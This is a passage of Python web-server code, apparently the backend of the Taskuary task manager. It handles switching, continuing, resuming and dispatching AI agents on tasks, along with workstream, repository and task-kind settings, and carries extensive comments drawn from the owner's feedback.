    coding = str(task.get('Kind') or '').lower() in hub_agents.CODING_KINDS
    o = _ready_ai(pick, coding)
    from . import workerstate as ws
    asked = [r for r in ws.status(store, task_id)['requests'] if ws.own_question(r)]     # ...its question goes on with the work (ws.carry)
    # ...AND WORK HE STOPPED IS OWED, as work at his press is (rule 13; the live app, 2026-12-08: Stop, then the pick, and his line stood unanswered)
    # ...and so is a turn that FAILED (the owner, 2026-12-09: "if you switch ai on top it did not continue" - its AI's budget was used up)
    at_work = task.get('Status') not in ('done', 'dropped') and (store.last_worker_event(task_id, skip=ws.NOTES) or {}).get('Kind') in ('stopped', 'failed')
    if (s := general.session_for(task_id)) and not coding and s.pick == pick and (model or s.model) == s.model:
        # ...THE AI ALREADY ON IT IS NO HAND-OVER: its live session, context and process stay, and Continue's road goes on with it - stopping
        # it, closing it and opening the same AI again cost every Continue a fresh CLI and a reload (the replay walk, 2026-12-11: 20 s against 13)
        return None, at_work                 # ...nothing stopped, so nothing owed: a turn at work goes on as it is, and a bare pick only switches
    if s:
        at_work = at_work or bool(s.busy)
        if s.busy and turnend.stop(store, task_id):
            end = time.time() + 5
            while s.busy and time.time() < end: time.sleep(0.05)
        hub_term.close(s.sid)
    elif (live := hub_term.session_for(task_id)) and live.alive:
        at_work = True
        try: _pause_task(task_id)
        except HTTPException: hub_term.close(live.sid)       # nothing of it to save: it goes all the same
    store.audit('task', task_id, 'ai_switched', ACTOR, detail={'to': o['label'] + (f' ({model})' if model else ''), 'pick': pick, 'model': model or ''})
    if task.get('SwarmPick'): store.lead_swarm(task_id, pick)
    store.keep_picked(task_id, pick, model)
    brain = pick[4:] if coding and pick.startswith('cli:') else None
    if brain:                       # ...kept as his choice, which every later start reads (general.picked_cli); a session of the old CLI that idled out is over
        store.save_session(task_id, pick, model or '', '', '')
        from . import acpcoding
        acpcoding.IDLED.pop(task_id, None)
    if coding: general.on_card(store, task, None if brain else pick, brain)
    if coding and not brain:
        try: general.place_coding(store, task_id)
        except ValueError as e: raise HTTPException(422, str(e))
    if not brain:
        try: ws.carry(store, task_id, asked, general.start_session(store, task_id, model=model or None, pick=pick, actor=ACTOR).sid)
        except (ValueError, RuntimeError) as e: raise HTTPException(422, str(e))
    return brain, at_work


@app.post('/api/tasks/{task_id}/continue-work')
def continue_work(task_id: int, body: ContinueBody = None):
    """CONTINUE SESSION - one road for every agent (A19, the owner, 2026-09-25: "should work for both coding and non coding
    agents? Maybe add a new prompt inside that continue session"). A regular agent resumes its saved conversation; a
    coding agent reopens its own CLI session by the id its CLI gave it, or - where there is none to reopen - a fresh
    one seeded with the handover. The owner's note, when there is one, is the first thing it hears."""
    from . import general as _g
    if body and body.pick and not (body.note or '').strip() and not body.images and _keep_for_next(task_id, body.pick, body.model):
        return {'continued': False, 'later': True, 'taskId': task_id}
    if not (body and (body.pick or (body.note or '').strip() or body.images)) and (n := _g.next_ai(store, task_id)): body = ContinueBody(**n)      # ...Continue after a Stop goes on, on it
    brain, at_work = _take_ai(task_id, body.pick, body.model) if body and body.pick else (None, False)
    # ...A PICK WITH NO LINE ONLY SWITCHES, unless work is owed on it (locked rule 4; walk 28, Q2: the new AI ran, searched again and asked
    # a second question under the first; walk 30, C: a done task ran a 2-minute turn re-checking three sites before he typed a word): what stands
    # is carried over (ws.carry), and his next line, answer or press starts the next run, on the AI he picked. Work stopped goes on, on it
    if body and body.pick and not (body.note or '').strip() and not body.images and not at_work:
        return {'continued': False, 'switched': True, 'taskId': task_id}
    if (t := store.get_task(task_id)) and not _g.on_card(store, t) and (why := _brainless(not _g.handles(t))): raise HTTPException(422, why)
    from . import asks
    asks.mark(store, task_id)          # the owner picked it up again: it reports back like an ask
    from . import continuity, general
    task = store.get_task(task_id)
    if not task: raise HTTPException(404, 'task not found')
    if task.get('Status') == 'dropped': raise HTTPException(409, 'This task was dismissed.')
    note = ' '.join(str((body.note if body else '') or '').split())[:4000]
    imgs = prompt_images(body.images if body else [])
    # ...A HELD STRANGER'S TASK CONTINUES BEHIND ITS TRUST, as every start does (origin.hold): a note is his line (take_line, below - kept behind
    # Trust on a task a stranger's mail started, on to the agent on his own), and a bare Continue says the hold's line - it opened a session
    # whose turn the hold refused, and answered "continued" with nothing at work
    from . import origin
    if (h := origin.hold(store, task_id)) and not note and not imgs: raise HTTPException(409, h['line'])
    # ...A PICTURE WITH NO WORDS IS A LINE OF HIS TOO (the attach stress rounds, 2026-11-18): Continue's box sends one alone, and only a note
    # took this road - a chat's rode Taskuary's own brief with no pill of his, a coding session reopened on the resume prompt alone
    if note or imgs:
        # A NOTE IS A LINE THE OWNER TYPED, and takes the one road every typed line takes (general.take_line): kept as his, the turn at work
        # from the press, then whatever agent works the task reopened, woken or started by its own starter - a coding session that ended
        # (its own conversation, else a fresh one with the handover), one that idled out, one at rest. What came in since rides as Taskuary's
        extra = general.relayed(note, (body.context if body else '') or '')
        told = '\n\n'.join(x for x in [continuity.news_block(store, task_id), f'{general.RELAY} {extra}' if extra else ''] if x) if general.handles(task) else ''
        try: out = general.to_agent(store, task_id, note, ACTOR, frm='owner', files=imgs or None, wait=False,
                                     **({'delivery_instructions': told} if told else {}))
        except (ValueError, RuntimeError) as e: raise HTTPException(422, str(e))
        kind = 'general' if general.handles(task) else 'coding'
        store.audit('task', task_id, 'continue-work', ACTOR, detail={'kind': kind, 'note': True})
        from . import outcomes
        outcomes.record(store, 'agent.continued', 'task', task_id, ACTOR, next_move=note, facts={'door': 'continue-work', 'kind': kind})
        return {'continued': not (isinstance(out, dict) and out.get('held')), 'taskId': task_id, 'kind': kind, **(out if isinstance(out, dict) else {})}
    if general.handles(task):
        # THE THREAD MOVED AFTER ITS LAST TURN: the mail that reopened the task goes in first, in the turn's instructions - "pick up
        # where work stopped" alone woke the assistant at "reply sent, task closed" while two people had since asked for more (2026-10-14)
        news = continuity.news_block(store, task_id)
        if not general.provider_options(store): raise HTTPException(422, f"Connect an AI under {words.name('ai')} to continue this work.")
        general.reopen(store, task_id, ACTOR)
        # THE TURN LEADS WITH WHAT CAME IN (2026-11-03, as ingest.carry_on_turn): the news, then Resume's words, filed as Taskuary's brief
        brief = '\n\n'.join(x for x in [news, continuity.RESUME_PROMPT] if x)
        store.add_comment(task_id, general.BRIEF_ACTOR, general.USER_TYPE, brief)
        turn = '\n\n'.join(x for x in [news, continuity.RESUME_PROMPT] if x)
        def go():
            # ...ON THE ONE ROAD A LINE TAKES (general.say_line): a session that ended under the press - a CLI that died, still closing - hands
            # the turn once to a fresh one; started here on its own, the turn met "this assistant session has ended" and nothing said so
            got = []
            try:
                try: general.say_line(store, task_id, turn, imgs or None, actor=ACTOR, started=got.append, brief=True, kept=True)
                except general.Stopped: pass       # the owner stopped it again: nothing to say
                except Exception as e:
                    # ...a turn that fails is its run's own failure, said by the run (workerstate `failed`) with Try again: a line here said it
                    # twice, "Failed - Claude: API Error ..." over "The session could not continue: ..." (the desktop run, 2026-11-04)
                    if not got: _walk_cannot(task_id, f'The session could not continue: {e}. Your saved conversation is still here.')
                    else: logger.info(f'task {task_id}: the continued turn failed - {e}')
            finally: turnend.unstart(store, task_id)
        # marked HERE, as /resume and the walk are: the page reloads the conversation the moment this answers, before the thread has
        # a session, read "nothing running" and never looked again - Continue and Try again left the new turn unseen (the agents walk,
        # 2026-10-26)
        turnend.start(store, task_id)
        threading.Thread(target=go, daemon=True, name=f'continue-{task_id}').start()
        store.audit('task', task_id, 'continue-work', ACTOR, detail={'kind': 'general', 'note': False})
        from . import outcomes
        outcomes.record(store, 'agent.continued', 'task', task_id, ACTOR, next_move='', facts={'door': 'continue-work', 'kind': 'general'})
        return {'continued': True, 'taskId': task_id, 'kind': 'general'}
    # ...handed to another CLI, its conversation is the one CLI's it was made in: the new one starts fresh, seeded with the handover
    row, _why = (None, '') if brain else _resumable(task_id)
    if row and (b := _g.picked_cli(store, task_id, row)) and b != row.get('Brain'): row, brain = None, b
    # CONTINUE IS THE SAME CLI (the owner, 2026-09-30: "it should start as codex if i hit continue of course"): the one that made
    # the conversation, else the one that last worked the task - never whatever the default happens to be today
    last = row or store.last_transcript(task_id) or {}
    brain = brain or ((_g.picked_cli(store, task_id, last) or last.get('Brain') or None) if isinstance(last, dict) else None)
    # ...and a reply the owner has since SENT is said too: a fresh session told nothing drafted it again (2026-10-20)
    sent = continuity.sent_block(store, task_id, quote=0, cmd='`taskuary --follow-up --reply "<text>"`')
    fresh = lambda: continue_task(task_id, CodeBody(brain=brain, model=_g.picked_on(store, task_id, f'cli:{brain}') or None, instruction=continuity.RESUME_PROMPT + (f'\n\n{sent}' if sent else '')))
    if row:
        # the conversation belongs to the CLI that made it; when THAT CLI cannot open now (out of sessions, signed out), a fresh
        # session seeded with the handover is the way on - not an error (the owner, 2026-09-30, TQ-0887: codex made it, codex was
        # unavailable, and every Continue failed)
        # a CODING agent is told of the new mail by terminal.resume_seed - a count and the context file that holds it whole. The
        # mail itself must not ride the instruction: it was labelled the owner's words, clipped at the tty's ~1 KB command line,
        # and left sitting unsent on the prompt (the owner, 2026-10-14)
        try: out = continue_session(task_id, CodeBody())
        except HTTPException as e:
            if e.status_code != 422: raise
            store.add_comment(task_id, 'router', 'agent', f"{brain or row['Agent']} could not reopen its conversation ({e.detail}); "
                                                          f"starting a fresh {brain or 'agent'} session with the handover instead.")
            row, out = None, fresh()
    else: out = fresh()
    store.audit('task', task_id, 'continue-work', ACTOR, detail={'kind': 'coding', 'resumed': bool(row), 'note': False})
    if not row:                                      # a resumed one was recorded by continue_session itself: one act, one row
        from . import outcomes
        outcomes.record(store, 'agent.continued', 'task', task_id, ACTOR, next_move='', facts={'door': 'continue-work', 'kind': 'coding'})
    return {'continued': True, 'taskId': task_id, 'kind': 'coding', 'resumed': bool(row), **(out if isinstance(out, dict) else {})}


@app.post('/api/tasks/{task_id}/comments')
def comment(task_id: int, body: TextBody):
    store.add_comment(task_id, ACTOR, 'human', body.body)
    return {'ok': True}


@app.get('/api/assistant/previous-work')
def previous_work():
    from . import continuity
    return {'data': continuity.previous_work(store)}


_RESUME_LOCK = threading.Lock()


def _resume_assistant(task_id):
    from . import continuity, general
    try:
        news = continuity.news_block(store, task_id)     # the mail since, or that its reply already went (2026-10-20)
        general.say_line(store, task_id, continuity.RESUME_PROMPT, actor=ACTOR, as_owner=False, echo=False, delivery_instructions=news or None)
    except Exception as e:
        _walk_cannot(task_id, f'The session could not resume: {e}. Your saved conversation is still here.')
    finally:
        turnend.unstart(store, task_id)


@app.post('/api/tasks/{task_id}/resume')
def resume_previous_work(task_id: int, background: BackgroundTasks):
    from . import continuity, general
    with _RESUME_LOCK:
        task = store.get_task(task_id)
        if not task: raise HTTPException(404, 'task not found')
        if task.get('Status') == 'dropped': raise HTTPException(409, 'This task was dismissed.')
        review = waiting_row(store, task_id)
        if review: return {'action': 'review', 'reviewId': review['ReviewId'], 'taskId': task_id}
        # A finished task is not a closed conversation. The agent's own session is still there to
        # pick up - and picking it up means there is live work again, so the task comes back to the
        # work tab rather than running invisibly behind a done row (the owner, 2026-09-15).
        reopened = task.get('Status') not in ('open', 'waiting', 'in_progress')
        if turnend.starting(store, task_id) or any(s.task_id == task_id and s.alive for s in list(hub_term.SESSIONS.values())):
            return {'action': 'open', 'taskId': task_id}
        if general.handles(task) and not general.provider_options(store):
            raise HTTPException(422, f"Connect an AI under {words.name('ai')} to resume this work.")
        if reopened: store.update_task(task_id, {'Status': 'in_progress'}, ACTOR)
        turnend.start(store, task_id)
    if general.handles(task):
        background.add_task(_resume_assistant, task_id)
    else:
        sent = continuity.sent_block(store, task_id, quote=0, cmd='`taskuary --follow-up --reply "<text>"`')
        try: continue_task(task_id, CodeBody(instruction=continuity.RESUME_PROMPT + (f'\n\n{sent}' if sent else '')))
        finally: turnend.unstart(store, task_id)
    return {'action': 'open', 'taskId': task_id}



def _start_chosen(tid: int, kind: str, was: str, background) -> dict:
    """WHO DOES IT, CHANGED TO AN AGENT, STARTS THAT AGENT (the owner, 2026-11-11: "i changed task to general agent and nothing happened"):
    by the one dispatch door, so a start that cannot happen is kept on the task as any other (_start_failed) - and said in this press's
    answer (`why`), never the change's failure: who does it is changed whatever became of the start. {} where nothing is to start.
    An untrusted sender's task waits behind its Trust as every start does (origin.hold): its line is the why, and Trust starts it (_trusted_starts)."""
    # ...and the kind it ALREADY has, picked again, starts that agent too (the rail walk, 2026-11-12: a watched task triage had left general
    # with no agent on it - "agent · general" was drawn chosen and pressing it did nothing). One at work already is the dispatch's 409: nothing new
    from . import origin
    if kind not in task_kinds.AGENT or (store.get_task(tid) or {}).get('Status') in ('done', 'dropped'): return {}
    if (h := origin.hold(store, tid)): return {'started': False, 'why': h['line']}
    try: out = dispatch_task(tid, DispatchBody(kind=kind, handed=was not in task_kinds.AGENT), background)
    except HTTPException as e: return {} if e.status_code == 409 else {'started': False, 'why': str(e.detail or 'the agent did not start')}   # 409: one is at work on it already
    return {'started': bool(out.get('started') or out.get('existing')), **({'why': out['reason']} if out.get('reason') else {})}

def _pressed_on(task_id: int, body) -> int:
    """The task the press was made on: the goal a step was started from (DispatchBody.via, only the step's own parent), else the task."""
    via = getattr(body, 'via', None)
    return int(via) if via and (store.get_task(task_id) or {}).get('ParentId') == int(via) else task_id

def _start_failed(task_id: int, e):
    """A START THAT FAILED IS LEFT ON THE TASK, where the Advisor reads what failed: said only in the answer, the line over it still
    advised the move from before the press, as if the agent had started (the advisor matrix, 2026-10-19)."""
    from . import failures
    try: failures.record(store, task_id=task_id, kind='dispatch.prepare', error=e, what='the agent did not start')
    except Exception as x: logger.debug(f'task {task_id}: the failed start was not kept - {x}')

def _start_went(task_id: int):
    """...and A START THAT WENT clears it: the failure is the newest act on the task, so the Advisor kept saying the agent did not start
    over one that had, once pressed again (the matrix's verify, 2026-10-20). Written only over a failed start, so nothing else moves."""
    last = (store.operations_for(task_id) or [{}])[-1]
    if last.get('Kind') == 'dispatch.prepare' and last.get('Status') == 'error':
        import uuid
        store.add_operation({'OpId': uuid.uuid4().hex[:12], 'Kind': 'dispatch.prepare', 'TargetKind': 'task', 'TargetId': int(task_id), 'ParamsJson': '{}',
                             'Version': 1, 'Status': 'done', 'OutcomeJson': json.dumps({'what': 'the agent started'})})

@app.post('/api/tasks/{task_id}/dispatch')
def dispatch_task(task_id: int, body: DispatchBody, background: BackgroundTasks):
    task = store.get_task(task_id)
    if not task: raise HTTPException(404, 'task not found')
    if why := _no_brain(task, body): _start_refused(task_id, body, why)
    from . import asks
    asks.mark(store, task_id)          # the owner started it - the button or the assistant: it reports back like an ask
    try:
        out = _dispatch_task_to_its_agent(task_id, body, background)
        if isinstance(out, dict) and (out.get('started') or out.get('existing')): _start_went(_pressed_on(task_id, body))
        return out
    except HTTPException as e:
        # a repository the agent cannot open - none chosen, several plausible, a path that is gone - is a
        # DECISION for the owner, shown as a visible choice, never a session in some other checkout (PW-095)
        from . import funnel
        if e.status_code == 422 and funnel.needs_repo(e):
            funnel.hold_for_repo(store, task_id, str(e.detail or ''))    # ...and the task keeps saying so after the answer is gone
            return {'dispatch': 'needs_repo', 'started': False, 'existing': False, 'agent': body.agent or hub_agents.coding_role(store), 'taskId': task_id,
                    'ref': task_ref(task_id), 'reason': str(e.detail or '')}
        if e.status_code < 422 or isinstance(e, StartRefused): raise
        _start_refused(task_id, body, e.__context__ if isinstance(e.__context__, Exception) else str(e.detail or 'the agent did not start'))
    except Exception as e: _start_refused(task_id, body, e)


class StartRefused(HTTPException):
    "A start that did not happen, as the 422 its door answers - with the way past it (`fix`), which every caller and the page read."
    def __init__(self, c: dict): super().__init__(422, c['sentence']); self.fix, self.retry = c['fix'], c['retry']

@app.exception_handler(StartRefused)
async def _start_refused_answer(_request, e: StartRefused):
    return JSONResponse(status_code=422, content={'detail': e.detail, 'fix': e.fix, 'retry': e.retry})

def _start_refused(task_id: int, body, e):
    """A START THAT FAILED is said once, with its fix (failures.classify) - a refusal at the door as much as a failure under it: no AI to
    run on answered a bare 422 with no Connect an AI beside it, and a missing coding tool 500 with the raw "FileNotFoundError: [Errno 2] ...
    'claude'" (the dead-end walk, 2026-10-18). Kept on the task too (_start_failed). Raised, so a caller in code meets it as the
    exception it always was - never a JSON answer to misread."""
    from . import failures
    logger.warning(f'dispatch of task {task_id} failed: {e}')
    c = failures.classify(e, act='dispatch.prepare')
    if task_id: _start_failed(_pressed_on(task_id, body), e)
    raise StartRefused(c)


class WorkstreamBody(BaseModel):
    workstream: str = ''


@app.get('/api/workstreams')
def list_workstreams():
    """The owner's profiles, for the task's picker, the labels and a connection card's picker (workstreams.py). Proposed ones are the
    Advisor's cards, not here."""
    return {'data': [{k: w[k] for k in ('slug', 'name', 'about', 'personal', 'status')} for w in hub_ws.shown(store)]}


class AccountProfileBody(BaseModel):
    workstream: str = ''; source_id: int | None = None

@app.put('/api/connectors/{cid}/workstream')
def set_account_workstream(cid: int, body: AccountProfileBody):
    """The Profile picker on a connection card (the owner, 2026-11-26): this account is one profile's, or every profile's ('')."""
    try: return hub_ws.tag_account(store, body.workstream, connector_id=cid, source_id=body.source_id, actor=ACTOR)
    except ValueError as e: raise HTTPException(422, str(e))


class WorkstreamsAnswerBody(BaseModel):
    items: list = []


# WHAT YOU WORK ON, CHANGED LATER (the owner, 2026-11-06): setup's list, on About you - renamed, ticked Personal, left out or kept
@app.get('/api/about/workstreams')
def about_workstreams():
    from . import firstrun
    return firstrun.workstreams_page(store)


@app.put('/api/about/workstreams')
def put_about_workstreams(body: WorkstreamsAnswerBody):
    """The rows the owner changed, each {slug, name, personal, keep} - as the setup screen's answer, one left out kept to tick again."""
    from . import firstrun
    return firstrun.answer_workstreams(store, body.items, ACTOR)


class NewProfileBody(BaseModel): name: str = ''

@app.post('/api/about/workstreams')
def add_about_workstream(body: NewProfileBody):
    """About you's "Add a profile" (the owner, 2026-11-26): he names it there; its accounts are then tagged on their connection cards."""
    from . import firstrun
    name = ' '.join(body.name.split())[:60]
    if not name: raise HTTPException(422, 'give the profile a name')
    # ...one he put by (unticked in the list), named again, comes back with what it was placed by - "there is already a profile" was said of
    # a row that stood unticked; only a kept one is refused
    if (had := hub_ws.get(store, hub_ws.slugify(name))) and had['status'] != 'proposed': raise HTTPException(422, f'there is already a profile called {name}')
    hub_ws.upsert(store, {'name': name}, ACTOR)
    return firstrun.workstreams_page(store)


@app.put('/api/tasks/{task_id}/workstream')
def set_task_workstream(task_id: int, body: WorkstreamBody):
    """Move a task to a workstream - the picker on the task, as the repo picker moves it to a checkout (the owner, 2026-11-01). Its
    messages and ideas follow, and the people on it are placed in that workstream from now on."""
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    try: out = hub_ws.set_task(store, task_id, body.workstream, 'owner')
    except ValueError as e: raise HTTPException(422, str(e))
    return {**out, 'label': hub_ws.label(store, out['workstream'])}


class RepoBody(BaseModel):
    repo: str | None = None          # None clears the tag and lets Taskuary guess again
    path: str | None = None          # set the agent's local path for it, if it has none
    agent: str = ''                  # blank: the coding agent (agents.coding_role)
    restart: bool = False            # close the session that is in the wrong tree and reopen here

def _coder(agent: str = '') -> str:
    """The agent row whose checkouts a repo picker reads: the one named, else the coding agent by its kind. A name that is
    gone - a page still sending an old name - reads the coding agent too, not an empty map."""
    return agent if agent and store.get_agent(agent) else hub_agents.coding_role(store)

def _repo_rows(task_id: int, agent: str = ''):
    """Every repo Taskuary knows, ranked for this task, with whether the agent can open it. A repo
    in SOUL.md with no local path is listed and flagged, not hidden - "we know what it is but not
    where it is" is the thing the owner has to fix, and it cannot be fixed invisibly."""
    row = store.get_agent(_coder(agent)) or {}
    prof = json.loads(row.get('Config') or '{}')
    paths, desc = (prof.get('cwd_map') or {}), hub_term.repo_map(store)
    tagged = hub_term.repo_tag(store.get_task(task_id) or {})        # the owner's pin - never the agent's own agent-repo: pick
    return [{'repo': r, 'score': sc, 'what': desc.get(r, ''), 'path': paths.get(r),
             'has_path': has, 'tagged': r == tagged,
             # a pathless repo is searched for on the spot, so the picker can offer the answer
             'found': None if has else hub_term.find_checkout(r, prof, seconds=1.5)}
            for r, sc, has in hub_term.rank_repos(store, task_id, prof)]

@app.get('/api/tasks/{task_id}/repos')
def task_repos(task_id: int, agent: str = ''):
    if not store.get_task(task_id): raise HTTPException(404, 'task not found')
    picked, why = hub_term.guess_repo(store, task_id, json.loads((store.get_agent(_coder(agent)) or {}).get('Config') or '{}'))
    return {'data': _repo_rows(task_id, agent), 'picked': picked, 'why': why}

@app.get('/api/repos')
def list_repos(agent: str = ''):
    """Every repo Taskuary knows, for a task that does not exist yet (the New card's picker). Alphabetical - there is no
    ask to rank against - and the flag the task-bound list carries: a repo with no local folder is listed, not hidden."""
    prof = json.loads((store.get_agent(_coder(agent)) or {}).get('Config') or '{}')
    paths, desc = (prof.get('cwd_map') or {}), hub_term.repo_map(store)
    return {'data': [{'repo': r, 'what': desc.get(r, ''), 'path': paths.get(r), 'has_path': bool(paths.get(r))}
                     for r in sorted(dict.fromkeys(list(desc) + list(paths)), key=str.lower)]}

@app.put('/api/tasks/{task_id}/repo')
def set_task_repo(task_id: int, body: RepoBody, background: BackgroundTasks = None):
    """Put this task in the right checkout. The `repo:` tag is the override that always wins over
    the guess, so this is also how you correct one - and because a running session is already in
    the wrong tree, `restart` closes it and opens a fresh one whose prompt names the new repo."""
    t = store.get_task(task_id)
    if not t: raise HTTPException(404, 'task not found')
    # Replacing a choice replaces what that task taught. Otherwise correcting repo A to repo B
    # would leave the same task as positive evidence for both projects forever.
    store.clear_project_evidence(task_id)
    # ...and the agent's own pick goes with it (repochoice.AGENT_TAG): the owner's word replaces it, and an unpin lets the agent choose afresh
    tags = [x for x in re.split(r'[\s,]+', str(t.get('Tags') or '')) if x and not x.startswith(('repo:', 'agent-repo:'))]
    if body.repo: tags.append(f'repo:{body.repo}')
    if body.repo: tags = [x for x in tags if x != 'held:repo']    # the question a held start asked (funnel.HELD_REPO) is answered
    store.update_task(task_id, {'Tags': ' '.join(tags)}, ACTOR)
    # a repo Taskuary knows about but has no path for cannot be opened - take the path here
    if body.repo and body.path:
        body.agent = _coder(body.agent)
        row = store.get_agent(body.agent)
        if not row: raise HTTPException(422, f'unknown agent: {body.agent}' if body.agent else 'no coding agent is set up to hold that path')
        if not Path(body.path).is_dir(): raise HTTPException(422, f'not a directory: {body.path}')
        prof = copy.deepcopy(cfg.get('agents', {}).get(body.agent) or json.loads(row.get('Config') or '{}'))
        prof.setdefault('cwd_map', {})[body.repo] = body.path
        cfg.setdefault('agents', {})[body.agent] = prof
        config.save(cfg)
        cli_connections.sync(cfg, store, body.agent)
    store.add_comment(task_id, ACTOR, 'human',
                      'Marked general - no repository. The session opens in the agent\'s own folder '
                      'and the prompt says there is no codebase to change.' if body.repo == hub_term.NO_REPO
                      else f'Repo set to {body.repo} - the session works there and the prompt says so.'
                      if body.repo else 'Cleared the repo - the coding agent picks it again when it starts.')
    store.audit('task', task_id, 'set_repo', ACTOR, detail={'repo': body.repo, 'path': body.path})
    if body.repo and body.repo != hub_term.NO_REPO:
        from .projects import learn_task_repository
        from . import routingmemory as rmem
        learn_task_repository(store, task_id, body.repo, ACTOR)
        # the project graph already weighted this choice; what it never did was tell the PROFILE.
        # "triage chose ledger and the owner moved the work to portal" is a pattern worth generalising,
        # and it reached LEARNED.md as nothing at all.
        if background is not None and str(t.get('Tags') or '').find(f'repo:{body.repo}') < 0:
            try: background.add_task(learning.learn_from, store, rmem.lesson(store, task_id, 'repository', body.repo), f'task{task_id}')
            except Exception as e: logger.debug(f'repo lesson skipped: {e}')
    from .docsync import sync_projects
    sync_projects(store, ACTOR)
    out = {'ok': True, 'repo': body.repo}
    if body.restart:
        live = hub_term.session_for(task_id)
        if live: hub_term.close(live.sid)
        out['session'] = start_session(store, task_id, body.agent, brain=getattr(body, 'brain', None))
    return out

class NotATaskBody(BaseModel):
    learn: bool = True
    # "archive it": off the pipe and closed, never deleted - the chat's own verb, and what
    # filing does anyway to a task an agent has worked (work_on_task)
    archive: bool = False
    # ...and the half the verdict never carried: WHERE it actually belongs. "Not for the agent"
    # says where the work does not go; only this says where it does, and the routing table had
    # no way to hold a system that is not a git repository at all (TQ-0501: clocking in is ADP).
    belongs_to: str | None = None

def report_not_for_me(m: dict, src: str, title: str = '') -> str:
    """A REPORT'S FINDING PUT DOWN FOR GOOD (the owner's GO, 2026-11-19): one plain line in his memory - the report, and what this finding
    is about - written as it stands (learning.say). The routing judge and triage read the whole memory (reports.judge_memory), so the
    next run of that finding makes no task. A finding has no sender or subject to key a verdict on; this is its whole lesson."""
    about = ' '.join(str(title or m.get('TriageTitle') or m.get('Subject') or 'this').split())[:160]
    line = f"Not for me: {m.get('SourceName') or 'this report'} findings about {about}"
    return learning.say(store, 'not_ours', src, line) or line


def _teach_not_a_task(m: dict, background=None):
    """The NOT A TASK verdict, written the SAME way whichever door it came through - the task
    list's "Not a task" and the timeline's "Not a task - just conversation" are one judgement
    and used to teach two different things (owner, 2026-08-30).

    It writes a memory note and NOTHING else. It used to also save a sender `ignore` POLICY,
    which quietly muted that address for good - a second, wider verdict the owner never asked
    for, hidden inside a button whose label says "not a task". Silencing a sender has its own
    button and always did ("Skip this sender"), where it is undoable and says what it does.

    Keyed on the topic where there is one and on the sender otherwise. With neither - a Teams
    chat has no address, and a two-word subject has no topic - there is nothing to key a note
    to, and a note keyed to nothing is a verdict against everyone, so none is written. The
    thread is still ruled either way: that is the ignore route the callers add."""
    # ...a report's finding is one plain line, the report and what it is about (report_not_for_me) - no sender, no subject to key it on
    if m.get('Channel') == 'report':
        src = f"msg{m['MessageId']}"
        report_not_for_me(m, src, (store.get_task(m['TaskId']) or {}).get('Title') if m.get('TaskId') else ''); return src
    em, topic = (m.get('FromEmail') or '').lower(), _topic_key(m)
    if not (em or topic): return None
    # ...what it teaches about the owner, in words, or nothing (learning.teach - the owner, 2026-10-27): the line is the record, its
    # evidence the message it was given on; the thread's own ruling is the ignore route the callers add, which an Undo takes back
    src = f"msg{m['MessageId']}"
    learning.teach_soon(store, 'not_a_task', src, _verdict_facts(m), 'subject' if topic else 'sender', topic or em,
                           background=background, stands=lambda: _put_down(m['MessageId']))
    return src


def _verdict_facts(m: dict = None, t: dict = None, said: str = '') -> str:
    """The item a verdict was given on, as the lesson writer reads it (learning.teach)."""
    m, t = m or {}, t or {}
    who = ' '.join(x for x in (m.get('FromName'), f"<{m['FromEmail']}>" if m.get('FromEmail') else '') if x)
    out = [f'{k}: {v}' for k, v in (('From', who), ('Channel', m.get('Channel')), ('Subject', m.get('Subject')), ('Task', t.get('Title')),
                                    ('Task summary', str(t.get('Summary') or '')[:400])) if v]
    if m.get('BodyText'): out.append('Body (start): ' + ' '.join(str(m['BodyText']).split())[:700])
    if said: out.append(f'What happened: {said}')
    # ...AND WHAT HE TYPED ON IT (walk 6, 2026-11-23: a Watch it press taught "paying invoices is someone else's" over his own "set the payment
    # up for my approval" on that task - the lesson writer was never shown it)
    from . import general
    if t.get('TaskId') and (his := [' '.join(str(c.get('Body') or '').split())[:300] for c in store.list_comments(t['TaskId'], internal=True)
                                    if c.get('ActorType') == general.USER_TYPE and not general.is_brief(c)]):
        out.append("The owner's own words on this task: " + ' / '.join(his[-6:]))
    return '\n'.join(out)


def _put_down(mid: int) -> bool:
    """Is the owner's put-down of this message still standing - its ignore route not taken back by an Undo?"""
    return bool(store._one("SELECT 1 FROM route WHERE MessageId=? AND Decision='ignore' AND RoutedBy=?", (mid, ACTOR)))

@app.post('/api/tasks/{task_id}/not-coding')
def not_coding(task_id: int, body: NotATaskBody = None, background: BackgroundTasks = None):
    """Owner verdict: real work, but not for the coding agent. The default is the other way
    round on purpose - everything that is work goes to the agent, which says "nothing to do
    here" when there is nothing - so this button is how the exceptions get taught: the task
    stays, on the owner's list, its live session (if any) is closed, and an evidence line says
    so for the next message like it."""
    t = store.get_task(task_id)
    if not t: raise HTTPException(404, 'task not found')
    live = hub_term.session_for(task_id)
    if live and live.alive: hub_term.close(live.sid)
    was = operations.verdict_of_task(store, task_id)
    store.update_task(task_id, {'Kind': 'task'}, ACTOR)
    store.clear_dispatch(task_id)
    belongs = (body.belongs_to if body else None)
    taught = _teach_not_coding(task_id, t, was, belongs, body is None or body.learn, background)
    store.add_comment(task_id, ACTOR, 'human', 'Not a coding task - kept on your list; the agent is off it.'
                      + (f" It belongs to {belongs.strip()}." if (belongs or '').strip() else ''))
    store.audit('task', task_id, 'not_coding', ACTOR, detail=dict(taught))
    return {'ok': True, 'kind': 'task', **taught}


def _teach_not_coding(task_id: int, t: dict, was: tuple, belongs_to: str = None,
                      learn_it: bool = True, background=None) -> dict:
    """The NOT-FOR-THE-AGENT verdict, written the SAME way whichever control gave it.

    There are two controls for one judgement - the button on the task and the kind selector beside
    it - and they used to teach different things: the button wrote the evidence line, the learned
    profile and the overturned-verdict record, while the selector, which is the one most people
    reach for, wrote the field and nothing else (TQ-0501, the owner: "i updated the type to 'your
    task'... does that trigger memory?" - it did not). Three writes:

    - the OVERTURNED VERDICT, so what triage said and what the owner made of it stay joined;
    - ONE learned line saying what kind of work this is for the owner and why (learning.teach) -
      which ingest.notes_for puts in front of triage on the next message about this sender or topic -
      or none when nothing general can be said: "not for the agent" alone teaches nothing (2026-10-27);
    - the ROUTING FACT, weighted and task-keyed (routingmemory) - and, when the owner typed one,
      WHERE the work actually lives, which is the half no verdict has ever carried.
    """
    was_kind, was_route = was if was else (None, None)
    operations.record_direct(store, 'task.set_kind', task_id, {'kind': 'task'}, ACTOR, {'kind': 'task'},
                             verdict=was_kind, route_id=was_route)
    msgs = store.list_messages(task_id)
    learned = None
    if learn_it:
        # ONE line, and it says what kind of work this is for the owner and why - "this is not for the agent" alone teaches nothing (the
